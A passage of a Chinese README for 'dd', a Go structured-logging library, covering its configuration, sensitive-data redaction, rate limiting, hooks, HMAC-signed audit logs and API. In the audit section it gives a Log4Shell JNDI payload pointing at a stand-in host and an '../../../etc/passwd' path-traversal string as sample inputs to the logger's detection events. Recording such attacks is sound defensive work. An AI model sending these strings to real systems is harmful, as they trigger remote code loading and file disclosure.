# DD - Go 结构化日志库

[![Go Version](https://img.shields.io/badge/Go-1.25+-00ADD8?style=flat&logo=go)](https://go.dev/)
[![Documentation](https://img.shields.io/badge/docs-cybergo.dev-blue.svg)](https://www.cybergo.dev/dd)
[![pkg.go.dev](https://pkg.go.dev/badge/github.com/cybergodev/dd.svg)](https://pkg.go.dev/github.com/cybergodev/dd)
[![License](https://img.shields.io/badge/license-MIT-brightgreen.svg)](LICENSE)
[![Security](https://img.shields.io/badge/security-policy-blue.svg)](SECURITY.md)

一个线程安全的 Go 结构化日志库，零外部依赖：文本/JSON 输出、内置敏感数据过滤、文件轮转、HMAC 签名审计日志。

**[English Documentation](README.md)** | **[www.cybergo.dev/dd](https://www.cybergo.dev/dd)**

---

## 特性

| 特性 | 说明 |
|------|------|
| **线程安全** | 所有方法可并发使用；热路径无锁读取 |
| **热路径零分配** | 缓冲池复用，简单/结构化/JSON 日志均为 0 次分配 |
| **结构化日志** | 类型安全字段构造器、文本/JSON 格式、可自定义 JSON 字段名 |
| **敏感数据过滤** | 69 个内置模式（凭据、银行卡、令牌、JNDI/Log4Shell），支持自定义正则 |
| **日志限流** | 按秒的消息/字节预算，支持丢弃或采样策略 |
| **文件输出** | 按大小轮转、gzip 压缩、按时间/数量清理 |
| **审计与完整性** | 安全事件审计，逐行 HMAC 签名与校验 |
| **生命周期钩子** | 日志前后、过滤、轮转、关闭、错误钩子 |
| **零依赖** | 仅使用 Go 标准库 |

---

## 安装

```bash
go get github.com/cybergodev/dd
```

**要求:** Go 1.25+

API 文档：[pkg.go.dev/github.com/cybergodev/dd](https://pkg.go.dev/github.com/cybergodev/dd)

---

## 快速开始

### 包级函数

```go
package main

import "github.com/cybergodev/dd"

func main() {
    // 零配置 - 直接使用包级函数（默认级别 Info）
    dd.Debug("调试信息")  // 默认不可见（默认级别为 Info）
    dd.Info("应用启动")
    dd.Warn("缓存未命中")
    dd.Error("连接失败")
    // dd.Fatal("严重错误")  // 通过 os.Exit(1) 终止进程

    // 带字段的结构化日志
    dd.InfoWith("请求处理完成",
        dd.String("method", "GET"),
        dd.Int("status", 200),
        dd.Float64("duration_ms", 45.67),
    )
}
```

### 文件日志

```go
package main

import (
    "log"

    "github.com/cybergodev/dd"
)

func main() {
    cfg := dd.DefaultConfig()
    cfg.Targets = []dd.OutputTarget{dd.FileOutput("logs/app.log")}

    logger, err := dd.New(cfg)
    if err != nil {
        log.Fatalf("创建日志器失败: %v", err)
    }
    defer logger.Close()

    logger.Info("应用启动")
    logger.InfoWith("用户登录",
        dd.String("user_id", "12345"),
        dd.String("ip", "192.168.1.100"),
    )
}
```

---

## 配置

### 预设配置

```go
// 默认 - Info 级别，文本格式，带调用者信息
logger, err := dd.New(dd.DefaultConfig())

// 开发环境 - Debug 级别，带调用者信息
logger, err := dd.New(dd.DevelopmentConfig())

// JSON - JSON 格式，Debug 级别
logger, err := dd.New(dd.JSONConfig())

// 生产环境 - Info 级别，JSON 格式，RFC3339 时间戳，带调用者信息
logger, err := dd.New(dd.ProductionConfig())
```

> 所有预设均默认启用基础敏感数据过滤（见[安全特性](#安全特性)）。
>
> 零值 `Config{}` 合法但**不**等价于 `DefaultConfig()`（Debug 级别、
> 时间/级别/调用者修饰均关闭）——请始终从 `DefaultConfig()` 或预设出发。

### 自定义配置

```go
cfg := dd.DefaultConfig()
cfg.Level = dd.LevelDebug
cfg.Format = dd.FormatJSON
cfg.DynamicCaller = true  // 显示调用者 文件:行号

// 文件输出与轮转
fileTarget := dd.FileOutput("logs/app.log") // 默认：100MB / 10 个备份 / 30 天 / 不压缩
fileTarget.MaxSizeMB = 100                  // 100MB 时轮转
fileTarget.MaxBackups = 10                  // 保留 10 个备份
fileTarget.MaxAge = 30 * 24 * time.Hour     // 30 天后删除
fileTarget.Compress = true                  // Gzip 压缩旧文件
cfg.Targets = []dd.OutputTarget{fileTarget}

logger, err := dd.New(cfg)
if err != nil {
    log.Fatalf("创建日志器失败: %v", err)
}
defer logger.Close()
```

使用 `cfg.Clone()` 从基础配置派生独立副本：

```go
base := dd.DefaultConfig()
base.Format = dd.FormatJSON

appCfg := base.Clone() // JSON/Sampling/Security/Hooks/Audit 均为深拷贝
appCfg.Targets = []dd.OutputTarget{dd.FileOutput("app.log")}
```

### 输出目标

`Targets` 字段控制日志输出目标，使用辅助构造函数
（`Targets` 为空时输出到 stdout）：

```go
cfg := dd.DefaultConfig()
cfg.Targets = []dd.OutputTarget{
    dd.ConsoleOutput(),                  // 标准输出
    dd.FileOutput("logs/app.log"),       // 带轮转的文件输出
    dd.CustomOutput(customWriter),       // 任意 io.Writer
}
logger, err := dd.New(cfg)
```

### 配置包级函数

包级函数 (`dd.Debug()`, `dd.Info()` 等) 使用默认 logger。使用 `InitDefault()`
自定义其行为（可重复调用以重新配置；旧默认 logger 会在短暂排空延迟后关闭）：

```go
package main

import "github.com/cybergodev/dd"

func main() {
    // 配置包级函数使用的默认 logger
    cfg := dd.DefaultConfig()
    cfg.Level = dd.LevelDebug
    cfg.DynamicCaller = false  // 关闭调用者 文件:行号 输出

    if err := dd.InitDefault(cfg); err != nil {
        panic(err)
    }

    // 现在这些函数使用你的配置
    dd.Debug("调试信息")      // 无调用者信息
    dd.Info("应用启动")       // 无调用者信息

    // 重新启用调用者信息
    cfg.DynamicCaller = true
    if err := dd.InitDefault(cfg); err != nil {
        panic(err)
    }

    dd.Info("带调用者信息")    // 显示 文件:行号
}
```

也可以构建一个 logger 后用 `dd.SetDefault(logger)` 提升为全局默认。

### JSON 自定义

```go
cfg := dd.JSONConfig()
cfg.JSON.FieldNames = &dd.JSONFieldNames{
    Timestamp: "@timestamp",  // ELK 标准
    Level:     "severity",
    Message:   "msg",
    Caller:    "source",
    Fields:    "attributes",   // 自定义结构化字段名
}
cfg.JSON.PrettyPrint = true  // 开发环境美化输出

logger, err := dd.New(cfg)
if err != nil {
    log.Fatalf("创建日志器失败: %v", err)
}
```

> **注意:** `DefaultConfig()` 和 `DevelopmentConfig()` 中 `cfg.JSON` 为 `nil`
> （JSON 和 Production 预设已初始化）。要从这两个预设自定义 JSON 输出，
> 需先初始化：`cfg.JSON = dd.DefaultJSONOptions()`。

### JSON Lines（JSONL）保证

`FormatJSON` 输出即为 JSON Lines：每条日志恰好是 **一个紧凑 JSON 对象 + `\n`**，
以单次 `Write` 发给每个 writer。消息中的换行、控制字符、非法 UTF-8 均被转义，
每行都可独立解析。`BufferedWriter` 按行边界冲刷以换行符结尾的条目，
条目永远不会被轮转切开。两个注意事项：

- `cfg.JSON.PrettyPrint = true` 会使每条日志跨多行——**不再是合法 JSONL**；
  供聚合器/解析器逐行消费的文件目标请保持关闭。
- 预设时间戳为秒级精度（`RFC3339`）。需要亚秒级排序时设置
  `cfg.TimeFormat = time.RFC3339Nano`。

本库仅覆盖写入端：JSONL 文件的读回（以及经 `IntegritySigner.Verify` 的逐行校验）
由调用方实现——`bufio.Scanner`（超过 64KB 的大行需调大其缓冲）或
`json.Decoder` 均可。

---

## 安全特性

### 敏感数据过滤

敏感数据过滤在所有预设（`DefaultConfig()`、`DevelopmentConfig()`、
`JSONConfig()`、`ProductionConfig()`）中**默认启用**，使用基础模式集：

```go
logger, err := dd.New(dd.DefaultConfig()) // 基础过滤已生效
if err != nil {
    log.Fatalf("创建日志器失败: %v", err)
}

// 自动过滤（基础模式）
logger.Info("password=secret123")           // -> password=[REDACTED]
logger.Info("api_key=sk-abc123")            // -> api_key=[REDACTED]
logger.Info("credit_card=4532015112830366") // -> credit_card=[REDACTED]
// 邮箱地址需要完整过滤器：
//   cfg.Security = dd.SecurityConfigForLevel(dd.SecurityLevelStandard)
```

要调整覆盖范围，可将 `cfg.Security` 替换为以下预设之一：

| 预设 | 过滤器 | 覆盖范围 |
|------|--------|---------|
| `DefaultSecurityConfig()` | 基础 | 38 个模式：密码、API Key 与令牌（含 AWS 访问密钥）、银行卡号、SSN、手机号、数据库/消息队列连接串、PEM 私钥、JNDI 注入 |
| `SecurityConfigForLevel(SecurityLevelStandard)` | 完整 | 全部 69 个内置模式：额外增加邮箱、IP 地址（v4/v6）、JWT、混淆 JNDI 变体、国际标识符等 |
| `HealthcareConfig()` | 完整 + PHI | 完整 + 扩展医疗模式（诊断代码、病历号/患者 ID、HICN） |
| `FinancialConfig()` | 完整 + PCI | 完整 + 扩展金融模式（SWIFT/BIC、IBAN、CVV、银行账号、ABA 路由号） |
| `GovernmentConfig()` | 完整 + 身份 | 完整 + 扩展身份模式（护照、驾照、美国税号/EIN、英国 NINO、加拿大 SIN、案件号） |

也可使用 `SecurityConfigForLevel()` 按级别选择
（级别仅选择敏感数据过滤器；限流、审计、完整性签名需单独配置）：

```go
cfg.Security = dd.SecurityConfigForLevel(dd.SecurityLevelDevelopment) // 不过滤
cfg.Security = dd.SecurityConfigForLevel(dd.SecurityLevelBasic)       // 基础
cfg.Security = dd.SecurityConfigForLevel(dd.SecurityLevelStandard)    // 标准（完整过滤器）
cfg.Security = dd.SecurityConfigForLevel(dd.SecurityLevelStrict)      // 严格：完整 + 机密/内部标识模式
cfg.Security = dd.SecurityConfigForLevel(dd.SecurityLevelParanoid)    // 最高：严格 + ID、金额、UUID
```

### 自定义过滤规则

```go
// 从空过滤器开始...
filter := dd.NewEmptySensitiveDataFilter()
filter.AddPatterns(
    `(?i)internal_token[:\s=]+[^\s]+`,
    `(?i)session_id[:\s=]+[^\s]+`,
)

// ...或在内置过滤器上扩展：
// filter := dd.NewSensitiveDataFilter()                 // 完整过滤器（全部 69 个模式）
// filter := dd.DefaultSecurityConfig().SensitiveFilter  // 基础过滤器（38 个模式）
// filter.AddPatterns(`(?i)internal_token[:\s=]+[^\s]+`)

// NewCustomSensitiveDataFilter 会预先校验模式并返回错误
filter, err := dd.NewCustomSensitiveDataFilter(
    `(?i)internal_token[:\s=]+[^\s]+`,
    `(?i)session_id[:\s=]+[^\s]+`,
)
if err != nil { /* 无效模式 */ }

cfg := dd.DefaultConfig()
cfg.Security = &dd.SecurityConfig{
    SensitiveFilter: filter,
}
logger, err := dd.New(cfg)
if err != nil {
    log.Fatalf("创建日志器失败: %v", err)
}
```

过滤器还支持运行时管理：

```go
filter.AddPattern(`(?i)ssn[:\s=]+[^\s]+`) // 添加单个模式（带校验）
filter.PatternCount()                      // 已注册模式数量
filter.ClearPatterns()                     // 清除所有模式
filter.Disable() / filter.Enable()         // 开关切换（不丢失模式）
filter.IsEnabled()
filter.GetFilterStats()                    // dd.FilterStats: TotalFiltered、TotalRedactions、TotalTimeouts、PatternCount 等
```

### 关闭过滤（最高性能）

```go
cfg := dd.DefaultConfig()
cfg.Security = dd.SecurityConfigForLevel(dd.SecurityLevelDevelopment)
// 过滤器为 nil = 无模式扫描。消息大小 / writer 数量上限仍然生效。
```

### 日志速率限制

防止故障级联下的日志洪泛（组件异常循环打日志）。速率限制默认关闭，
通过 `SecurityConfig` 启用：

```go
cfg := dd.DefaultConfig()
cfg.Security.RateLimitConfig = dd.DefaultRateLimitConfig()
cfg.Security.RateLimitConfig.MaxMessagesPerSecond = 1000 // 默认: 10,000
cfg.Security.RateLimitConfig.MaxBytesPerSecond = 5 << 20 // 默认: 10MB
cfg.Security.RateLimitConfig.Strategy = dd.RateLimitStrategySample // 或 Drop（默认）

logger, err := dd.New(cfg)
```

| 策略 | 超限时的行为 |
|------|-------------|
| `RateLimitStrategyDrop` | 丢弃超限消息（默认） |
| `RateLimitStrategySample` | 每 `SamplingRate` 条保留 1 条 |
| `RateLimitStrategyThrottle` | 当前行为与 Drop 相同（logger 不会阻塞） |

> Fatal 级别消息始终绕过速率限制，保证 Fatal 日志不会被静默丢弃。
> 配置了 `Config.Audit` 时，超限事件会触发 `RATE_LIMIT_EXCEEDED` 审计事件。

---

## 结构化日志

### 字段类型

```go
logger.InfoWith("所有字段类型",
    dd.String("user", "alice"),
    dd.Int("count", 42),
    dd.Int64("id", 9876543210),
    dd.Float64("score", 98.5),
    dd.Bool("active", true),
    dd.Time("created_at", time.Now()),
    dd.Duration("elapsed", 150*time.Millisecond),
    dd.Err(errors.New("连接失败")),
    dd.ErrWithStack(errors.New("严重错误")), // 包含堆栈信息
    dd.Any("tags", []string{"vip", "premium"}),
)
```

### 字段链式

```go
// 创建带持久字段的日志条目
userLogger := logger.WithFields(
    dd.String("service", "user-api"),
    dd.String("version", "1.0.0"),
)

// 所有日志自动包含 service 和 version
userLogger.Info("用户认证成功")
userLogger.InfoWith("配置文件加载", dd.String("user_id", "123"))

// 继续链式添加字段
requestLogger := userLogger.WithFields(
    dd.String("request_id", "req-abc-123"),
)
requestLogger.Info("处理请求")
```

---

## 输出管理

### 多输出目标

```go
// 使用 Targets 同时输出到控制台和文件
cfg := dd.DefaultConfig()
cfg.Targets = []dd.OutputTarget{
    dd.ConsoleOutput(),
    dd.FileOutput("logs/app.log"),
}
logger, err := dd.New(cfg)

// 或使用 MultiWriter 实现高级场景
fileWriter, err := dd.NewFileWriter("logs/app.log", dd.DefaultFileWriterConfig())
if err != nil { /* 处理错误 */ }
defer func() { _ = fileWriter.Close() }() // 尽力清理

multiWriter := dd.NewMultiWriter(os.Stdout, fileWriter)

cfg = dd.DefaultConfig()
cfg.Targets = []dd.OutputTarget{dd.CustomOutput(multiWriter)}
logger, err = dd.New(cfg)
```

### 缓冲写入（高吞吐场景）

```go
fileWriter, err := dd.NewFileWriter("logs/app.log", dd.DefaultFileWriterConfig())
if err != nil { /* 处理错误 */ }

bufferedWriter, err := dd.NewBufferedWriter(fileWriter, dd.DefaultBufferedWriterConfig())
if err != nil { /* 处理错误 */ }
defer func() { _ = bufferedWriter.Close() }() // 重要: 会冲刷剩余数据并关闭底层 writer

cfg := dd.DefaultConfig()
cfg.Targets = []dd.OutputTarget{dd.CustomOutput(bufferedWriter)}
logger, err := dd.New(cfg)
```

### 动态 Writer 管理

```go
logger, err := dd.New()
if err != nil { /* 处理错误 */ }

fileWriter, err := dd.NewFileWriter("logs/dynamic.log", dd.DefaultFileWriterConfig())
if err != nil { /* 处理错误 */ }
defer func() { _ = fileWriter.Close() }() // 尽力清理；writer 生命周期独立于 AddWriter/RemoveWriter

if err := logger.AddWriter(fileWriter); err != nil { /* 处理错误 */ }
if err := logger.RemoveWriter(fileWriter); err != nil { /* 处理错误 */ }

fmt.Printf("Writer 数量: %d\n", logger.WriterCount())
```

---

## Context 与追踪

### Context 键

```go
ctx := context.Background()
ctx = dd.WithTraceID(ctx, "trace-abc123")
ctx = dd.WithSpanID(ctx, "span-def456")
ctx = dd.WithRequestID(ctx, "req-789xyz")

// 模式 1: 提取 context 值并传递给 WithFields
entry := logger.WithFields(
    dd.String("trace_id", dd.GetTraceID(ctx)),
    dd.String("span_id", dd.GetSpanID(ctx)),
)
entry.InfoWith("处理请求", dd.String("user", "alice"))

// 模式 2: 使用辅助函数提取
func extractTraceFields(ctx context.Context) []dd.Field {
    var fields []dd.Field
    if traceID := dd.GetTraceID(ctx); traceID != "" {
        fields = append(fields, dd.String("trace_id", traceID))
    }
    if spanID := dd.GetSpanID(ctx); spanID != "" {
        fields = append(fields, dd.String("span_id", spanID))
    }
    return fields
}

traceFields := extractTraceFields(ctx)
logger.InfoWith("用户操作", append(traceFields,
    dd.String("action", "login"),
)...)
```

> **注意:** 始终使用有效的父 context（如 `context.Background()`），不能使用 `nil`。
> 日志方法不接受 context 参数，因此 context 值**不会**被自动提取——
> 请按上面的示例在调用处显式作为字段传入。

### 自定义 Context 提取器

`ContextExtractors` 对每条日志执行。它们收到的是 `context.Background()`
（没有可传递的请求 context），因此只用于进程级全局信息——
主机名、服务名、环境：

```go
tenantExtractor := func(ctx context.Context) []dd.Field {
    hostname, _ := os.Hostname()
    return []dd.Field{dd.String("hostname", hostname)}
}

cfg := dd.DefaultConfig()
cfg.ContextExtractors = []dd.ContextExtractor{tenantExtractor}
logger, err := dd.New(cfg)
```

---

## 钩子（Hooks）

钩子在明确的生命周期节点执行。通过 `HooksConfig` 注册：

| 钩子事件 | 触发时机 |
|---------|---------|
| `HookBeforeLog` | 日志条目写入前（返回 error 可**中止**该条目；Fatal 除外——始终写入以保证进程终止） |
| `HookAfterLog` | 日志条目成功写入后 |
| `HookOnFilter` | 敏感数据被脱敏时（只携带字段键，绝不携带值） |
| `HookOnRotate` | 日志文件轮转时 |
| `HookOnClose` | logger 关闭时 |
| `HookOnError` | 写入出错时 |

```go
hooks := dd.NewHooksFromConfig(dd.HooksConfig{
    BeforeLog: []dd.Hook{
        func(ctx context.Context, hctx *dd.HookContext) error {
            fmt.Printf("日志前: %s\n", hctx.Message)
            return nil
        },
    },
    AfterLog: []dd.Hook{
        func(ctx context.Context, hctx *dd.HookContext) error {
            fmt.Printf("日志后: %s\n", hctx.Message)
            return nil
        },
    },
    OnError: []dd.Hook{
        func(ctx context.Context, hctx *dd.HookContext) error {
            fmt.Printf("错误: %v\n", hctx.Error)
            return nil
        },
    },
})

cfg := dd.DefaultConfig()
cfg.Hooks = hooks
logger, err := dd.New(cfg)

// 运行时注册更多钩子
if err := logger.AddHook(dd.HookOnRotate, func(ctx context.Context, hctx *dd.HookContext) error {
    fmt.Println("日志已轮转")
    return nil
}); err != nil { /* 处理错误 */ }
```

> 默认情况下，钩子执行在首个钩子返回错误时停止。设置
> `HooksConfig.ErrorHandler` 可执行全部钩子并将错误交给自定义处理器。

---

## 审计日志

### 审计事件

将审计配置挂到 logger 上，敏感数据脱敏与限流事件会自动记录为
签名或普通审计事件：

```go
cfg := dd.DefaultConfig()

auditCfg := dd.DefaultAuditConfig() // JSON 输出到 os.Stderr，异步缓冲 1000
cfg.Audit = &auditCfg               // 将审计事件接入 logger

logger, err := dd.New(cfg)
if err != nil { /* 处理错误 */ }
defer logger.Close()
```

或创建独立的审计日志器记录自身的安全检测——
脱敏、限流、ReDoS、安全违规、路径遍历、完整性违规均已作为事件类型内置：

```go
auditLogger, err := dd.NewAuditLogger(dd.DefaultAuditConfig())
if err != nil { /* 处理错误 */ }
defer auditLogger.Close()

// 记录安全事件
auditLogger.LogSensitiveDataRedaction("password=*", "password", "密码已脱敏")
auditLogger.LogPathTraversalAttempt("../../../etc/passwd", "路径遍历已阻止")
auditLogger.LogSecurityViolation("LOG4SHELL", "检测到可疑模式", map[string]any{
    "input": "${jndi:ldap://evil.com/a}",
})

// 还有: LogRateLimitExceeded, LogReDoSAttempt, LogIntegrityViolation
stats := auditLogger.Stats() // 按类型统计事件数
```

使用 `dd.VerifyAuditEvent(entry, signer)` 校验已写入的审计行。

### 日志完整性

```go
// 使用自动生成的密钥创建签名器
integrityCfg, err := dd.DefaultIntegrityConfigSafe()
if err != nil { /* 处理错误 */ }

signer, err := dd.NewIntegritySigner(integrityCfg)
if err != nil { /* 处理错误 */ }

// 签名日志消息
message := "关键审计事件"
signature := signer.Sign(message) // 格式: [SIG:timestamp:sequence:hmac]
fmt.Printf("已签名: %s %s\n", message, signature)

// 对消息及其结构化字段一起签名
sigWithFields := signer.SignFields("用户登录", []dd.Field{dd.String("user_id", "42")})

// 验证签名
result, err := signer.Verify(message + " " + signature)
if err == nil && result.Valid {
    fmt.Println("签名有效")
}
```

> 通过 `AuditConfig.IntegritySigner = signer` 将签名器接入审计输出。
> 每行审计独立签名（无链式关联）：校验可检测单行内容被篡改，
> 但无法检测整行被删除或重排——需按文件顺序逐行校验并检查序列号连续性。
> 签名器维护单调递增的序列号——可用 `GetSequence()`、`ResetSequence()`、
> `Stats()` 进行监控。

---

## 测试

### LoggerRecorder

使用 `LoggerRecorder` 在测试中捕获和断言日志输出：

```go
recorder := dd.NewLoggerRecorder()

// 创建写入到 recorder 的 logger
logger, err := recorder.NewLogger()
if err != nil { /* 处理错误 */ }

logger.InfoWith("用户登录",
    dd.String("user_id", "123"),
    dd.String("action", "login"),
)

// 断言捕获的条目
fmt.Printf("总条目数: %d\n", recorder.Count())          // 1
fmt.Printf("有条目: %v\n", recorder.HasEntries())        // true

// 检查最后一条
entry := recorder.LastEntry()
fmt.Printf("级别: %v\n", entry.Level)      // Info
fmt.Printf("消息: %s\n", entry.Message)    // "用户登录"

// 搜索条目
recorder.ContainsMessage("用户登录")           // true
recorder.ContainsField("user_id")             // true
recorder.GetFieldValue("user_id")             // "123"
recorder.EntriesAtLevel(dd.LevelInfo)         // []LogEntry{...}

// 其他方法
recorder.Entries()   // 全部捕获的条目
recorder.Clear()     // 测试用例间重置
recorder.SetFormat(dd.FormatJSON) // 以 JSON 模式解析输出
```

---

## 高级功能

### 日志采样

在高吞吐场景下减少日志量：

```go
cfg := dd.DefaultConfig()
sampling := dd.DefaultSamplingConfig() // Initial=100, Thereafter=100, Tick=1s
sampling.Thereafter = 10               // 之后每 10 条记录 1 条（按秒）
cfg.Sampling = &sampling
logger, err := dd.New(cfg)
// 每秒低于 100 条的流量不会触发采样，仅突发流量被削减
// 设 Tick=0 可改用进程生命周期计数器而非按秒预算
```

### 字段验证

强制字段键的命名规范：

```go
// 严格的 snake_case 验证
logger.SetFieldValidation(dd.StrictSnakeCaseConfig())

// 还有: StrictCamelCaseConfig(), DefaultFieldValidationConfig()
// 命名规范: NamingConventionSnakeCase, NamingConventionCamelCase,
//          NamingConventionPascalCase, NamingConventionKebabCase

// 自定义验证
fv := &dd.FieldValidationConfig{
    Mode:                     dd.FieldValidationWarn,
    Convention:               dd.NamingConventionSnakeCase,
    AllowCommonAbbreviations: true, // 接受 ID、URL、HTTP 等
    EnableSecurityValidation: true, // Log4Shell / 同形字符检测
}
logger.SetFieldValidation(fv)
```

> 日志方法不返回错误，因此 `Warn` 和 `Strict` 模式都只是向 stderr 输出诊断
> 信息，字段仍会被记录——`Strict` 仅改变诊断措辞。验证默认关闭。

### 动态级别解析

根据运行时条件动态调整日志级别：

```go
var errorCount atomic.Int64

resolver := func(ctx context.Context) dd.LogLevel {
    if errorCount.Load() > 100 {
        return dd.LevelWarn  // 高错误率下降低日志量
    }
    return dd.LevelDebug
}

// 构造期配置（Config.LevelResolver）
cfg := dd.DefaultConfig()
cfg.LevelResolver = resolver
logger, err := dd.New(cfg)

// 或运行时设置
logger.SetLevelResolver(resolver)
```

### 自定义 Fatal 处理器

`Fatal`/`Fatalf` 写入条目、刷新并关闭 logger，然后通过 `os.Exit(1)`
终止进程——defer 函数不会执行。设置 `FatalHandler` 可接管终止步骤；
它在 logger 已刷新并关闭**之后**运行，且**必须自行终止进程**
（若返回而不退出，程序将继续正常执行，defer 函数会运行）：

```go
cfg := dd.DefaultConfig()
cfg.FatalHandler = func() {
    // 此处 logger 已刷新并关闭。
    // 释放自有资源后退出：
    os.Exit(1)
}
logger, err := dd.New(cfg)
```

### 写入错误处理

默认情况下 writer 错误被静默忽略。设置处理器可将其路由到指标或备用输出：

```go
logger.SetWriteErrorHandler(func(w io.Writer, err error) {
    fmt.Fprintf(os.Stderr, "日志写入失败: %v\n", err)
})
```

### 优雅关闭

使用 `Shutdown` 进行带超时的安全关闭：

```go
logger, err := dd.New(dd.DefaultConfig())
if err != nil { /* 处理错误 */ }
defer func() {
    ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
    defer cancel()
    if err := logger.Shutdown(ctx); err != nil {
        fmt.Fprintf(os.Stderr, "日志器关闭错误: %v\n", err)
    }
}()
```

默认日志器也可以通过包级函数关闭：

```go
dd.InitDefault(dd.DefaultConfig())
defer dd.Close()                 // 简单关闭
dd.Shutdown(ctx)                 // 带超时的优雅关闭
```

### 调试工具

快速数据检查。`Text`/`JSON` 直接写入 stdout，**不经过**安全过滤——
切勿用于输出敏感数据：

```go
dd.Text(myStruct)                      // 格式化输出
dd.Textf("值: %v", data)               // 格式化文本
dd.JSON(myStruct)                      // 带调用者信息的 JSON
dd.JSONF("结果: %v", data)             // 格式化 JSON

// Print 系列: 经过默认 logger（LevelInfo，安全过滤）
dd.Print(myStruct)
dd.Printf("count=%d", n)

// Exit 辅助: 打印后 os.Exit(0) — 仅用于调试
dd.Exit(myStruct)
dd.Exitf("unreachable: %v", state)

// Text/JSON 也可通过 logger 实例调用
logger.Text(myStruct)
logger.JSON(myStruct)
```

---

## API 参考

### 日志级别

| 常量 | 值 | 说明 |
|------|----|------|
| `dd.LevelDebug` | 0 | 详细诊断信息 |
| `dd.LevelInfo` | 1 | 一般操作信息（默认） |
| `dd.LevelWarn` | 2 | 警告条件 |
| `dd.LevelError` | 3 | 错误条件 |
| `dd.LevelFatal` | 4 | 严重错误（终止进程） |

### 包级函数

```go
// 简单日志
dd.Debug(args ...any)
dd.Info(args ...any)
dd.Warn(args ...any)
dd.Error(args ...any)
dd.Fatal(args ...any)  // 终止进程

// 格式化日志
dd.Debugf(format string, args ...any)
dd.Infof(format string, args ...any)
dd.Warnf(format string, args ...any)
dd.Errorf(format string, args ...any)
dd.Fatalf(format string, args ...any)

// 结构化日志
dd.InfoWith(msg string, fields ...dd.Field)
dd.ErrorWith(msg string, fields ...dd.Field)
// ... DebugWith, WarnWith, FatalWith

// 全局 logger 管理
dd.InitDefault(cfg ...Config) error  // 初始化（或重新配置）默认 logger
dd.SetDefault(logger *Logger)
dd.Default() *Logger                 // 获取默认 logger
dd.DefaultWithErr() (*Logger, error) // 获取默认 logger 及初始化错误
dd.DefaultInitError() error          // 检查默认初始化是否失败
dd.SetLevel(level LogLevel) error
dd.GetLevel() LogLevel

// 通用级别日志
dd.Log(level LogLevel, args ...any)
dd.Logf(level LogLevel, format string, args ...any)
dd.LogWith(level LogLevel, msg string, fields ...Field)

// 级别检查函数
dd.IsLevelEnabled(level LogLevel) bool
dd.IsDebugEnabled()  // + IsInfoEnabled, IsWarnEnabled, IsErrorEnabled, IsFatalEnabled

// Print 函数（经过安全过滤，使用 LevelInfo）
dd.Print(args ...any)
dd.Println(args ...any)
dd.Printf(format string, args ...any)

// 字段链式（包级）
dd.WithFields(fields ...Field) *LoggerEntry
dd.WithField(key string, value any) *LoggerEntry

// 采样
dd.SetSampling(config *SamplingConfig)
dd.GetSampling() *SamplingConfig

// 生命周期
dd.Flush() error
dd.Close() error                       // 关闭默认日志器
dd.Shutdown(ctx context.Context) error // 带超时的优雅关闭
dd.AddWriter(w io.Writer) error
dd.RemoveWriter(w io.Writer) error
dd.WriterCount() int

// 调试工具（直接写 stdout，不过滤——见上面的调试工具说明）
dd.Text(data ...any) / dd.Textf(format string, args ...any)
dd.JSON(data ...any) / dd.JSONF(format string, args ...any)
dd.Exit(data ...any) / dd.Exitf(format string, args ...any)  // 打印后 os.Exit(0)
```

### Logger 方法

```go
logger, err := dd.New()

// 简单日志
logger.Info(args ...any)
logger.Infof(format string, args ...any)
logger.InfoWith(msg string, fields ...Field)

// 通用级别日志
logger.Log(level LogLevel, args ...any)
logger.Logf(level LogLevel, format string, args ...any)
logger.LogWith(level LogLevel, msg string, fields ...Field)

// Print 方法（经过安全过滤，使用 LevelInfo）
logger.Print(args ...any)
logger.Println(args ...any)
logger.Printf(format string, args ...any)

// 级别管理
logger.SetLevel(level LogLevel) error
logger.GetLevel() LogLevel
logger.IsLevelEnabled(level LogLevel) bool
logger.IsDebugEnabled() bool    // + IsInfoEnabled, IsWarnEnabled, IsErrorEnabled, IsFatalEnabled
logger.SetLevelResolver(resolver LevelResolver)
logger.GetLevelResolver() LevelResolver

// Writer 管理
logger.AddWriter(w io.Writer) error
logger.RemoveWriter(w io.Writer) error
logger.WriterCount() int

// 生命周期
logger.Flush() error
logger.Close() error
logger.Shutdown(ctx context.Context) error  // 带超时的优雅关闭
logger.IsClosed() bool

// 字段链式
logger.WithFields(fields ...Field) *LoggerEntry
logger.WithField(key string, value any) *LoggerEntry

// 安全
logger.SetSecurityConfig(config *SecurityConfig)
logger.GetSecurityConfig() *SecurityConfig
logger.ActiveFilterGoroutines() int32
logger.WaitForFilterGoroutines(timeout time.Duration) bool

// 错误处理
logger.SetWriteErrorHandler(handler WriteErrorHandler)

// Context 提取器
logger.AddContextExtractor(extractor ContextExtractor) error
logger.SetContextExtractors(extractors ...ContextExtractor) error
logger.GetContextExtractors() []ContextExtractor

// 钩子
logger.AddHook(event HookEvent, hook Hook) error
logger.SetHooks(registry *HookRegistry) error
logger.GetHooks() *HookRegistry

// 采样
logger.SetSampling(config *SamplingConfig)
logger.GetSampling() *SamplingConfig

// 字段验证
logger.SetFieldValidation(config *FieldValidationConfig)
logger.GetFieldValidation() *FieldValidationConfig
```

### 字段构造函数

```go
dd.String(key, value string)
dd.Int(key string, value int)
dd.Int8(key string, value int8)
dd.Int16(key string, value int16)
dd.Int32(key string, value int32)
dd.Int64(key string, value int64)
dd.Uint(key string, value uint)
dd.Uint8(key string, value uint8)
dd.Uint16(key string, value uint16)
dd.Uint32(key string, value uint32)
dd.Uint64(key string, value uint64)
dd.Float32(key string, value float32)
dd.Float64(key string, value float64)
dd.Bool(key string, value bool)
dd.Time(key string, value time.Time)
dd.Duration(key string, value time.Duration)
dd.Err(err error)                    // 错误字段（键: "error"）
dd.ErrWithKey(key string, err error) // 自定义键的错误字段
dd.ErrWithStack(err error)           // 带堆栈信息的错误
dd.Any(key string, value any)        // 任意类型
```

### 安全 API

```go
// 预设配置
dd.DefaultSecurityConfig() // 基础（所有预设的默认值）
dd.SecurityConfigForLevel(dd.SecurityLevelStandard) // 完整
dd.HealthcareConfig()      // 完整 + PHI
dd.FinancialConfig()       // 完整 + 金融
dd.GovernmentConfig()      // 完整 + 身份

// 按级别选择
dd.SecurityConfigForLevel(level SecurityLevel) *SecurityConfig
// 级别: SecurityLevelDevelopment, Basic, Standard, Strict, Paranoid

// 敏感数据过滤器
filter := dd.NewSensitiveDataFilter()          // 完整模式：全部 69 个内置模式
filter := dd.NewEmptySensitiveDataFilter()     // 无模式
filter, err := dd.NewCustomSensitiveDataFilter(patterns ...string)

// 过滤器方法
